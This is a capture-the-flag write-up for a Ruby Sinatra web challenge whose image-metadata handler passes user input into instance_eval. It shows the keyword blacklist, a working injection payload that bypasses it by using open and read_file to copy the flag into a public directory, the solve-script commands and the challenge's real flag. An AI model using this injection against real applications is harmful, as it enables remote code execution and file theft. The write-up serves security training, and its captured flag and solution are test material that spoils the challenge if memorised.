# PixelPerfect

## Category
Web (Ruby / Sinatra — dynamic code evaluation)

## Summary
PixelPerfect is a Sinatra image-processing app. Each line of user-supplied
"metadata" becomes a method call built by *string interpolation*:

```ruby
instance_eval("apply_#{directive}('#{value}')")
```

The `directive` (the part of the metadata line before the first `:`) is
interpolated **without escaping**, so a single quote breaks out of the intended
call and injects arbitrary Ruby. A naive blacklist
(`system|exec|\`|\$|eval|load|require|IO|File|#\{`) is meant to stop this, but the
class itself exposes a `read_file(path)` helper (which wraps `File.read`), and
`Kernel#open` is unrestricted — so the flag can be read and copied into the
statically-served `public/processed/` directory without using any blocked token.

## Steps
1. Review `app.rb`. The dangerous sink is line 58:
   `instance_eval("apply_#{directive}('#{value}')")`, reached from
   `POST /process` (`params[:metadata]`).
2. The filter (line 23) blocks `system exec \` $ eval load require IO File #{`,
   but `read_file` (line 230) and `open` are available in the `instance_eval`
   context.
3. Craft one metadata line whose key breaks out of `apply_<key>(` and whose value
   is a harmless filler:

   ```
   format('x'); open('public/processed/flag.txt','w'){|f|f.write(read_file('flag.txt'))}; read_file: x
   ```

   This evaluates to:

   ```ruby
   apply_format('x'); open('public/processed/flag.txt','w'){|f|f.write(read_file('flag.txt'))}; read_file('x')
   ```

   - `apply_format('x')` → valid method, `x` not whitelisted → no error
   - `open(...){...}` → writes `/app/flag.txt` content to `public/processed/flag.txt`
   - `read_file('x')` → `ENOENT`, swallowed by the per-directive rescue
4. GET `/processed/flag.txt` (Sinatra serves `public/` statically).

## Reproduce
```bash
python3 MetaCTF/PixelPerfect/solve.py --target http://<challenge-host>:8080
```

Local proof of the injection (plain Ruby, no rmagick needed):
```bash
cd /tmp/opencode/pixelperfect_test && ruby test_inject.rb
# [+] passed security scan
# Format not allowed: x
# [+] exfiltrated file content: SkillBit{REAL_FLAG_WOULD_BE_HERE}
```

## Flag
SkillBit{1nst4nc3_3v4l_m4k3s_y0ur_RMagick_g0_b00m}

Retrieved from the live instance via:
```bash
python3 MetaCTF/PixelPerfect/solve.py --target https://8bed81b3724f5974.live.sbhost.io/
```

(The local `flag.txt` is only the decoy `SkillBit{Fake_Flag_For_Testing}`.)
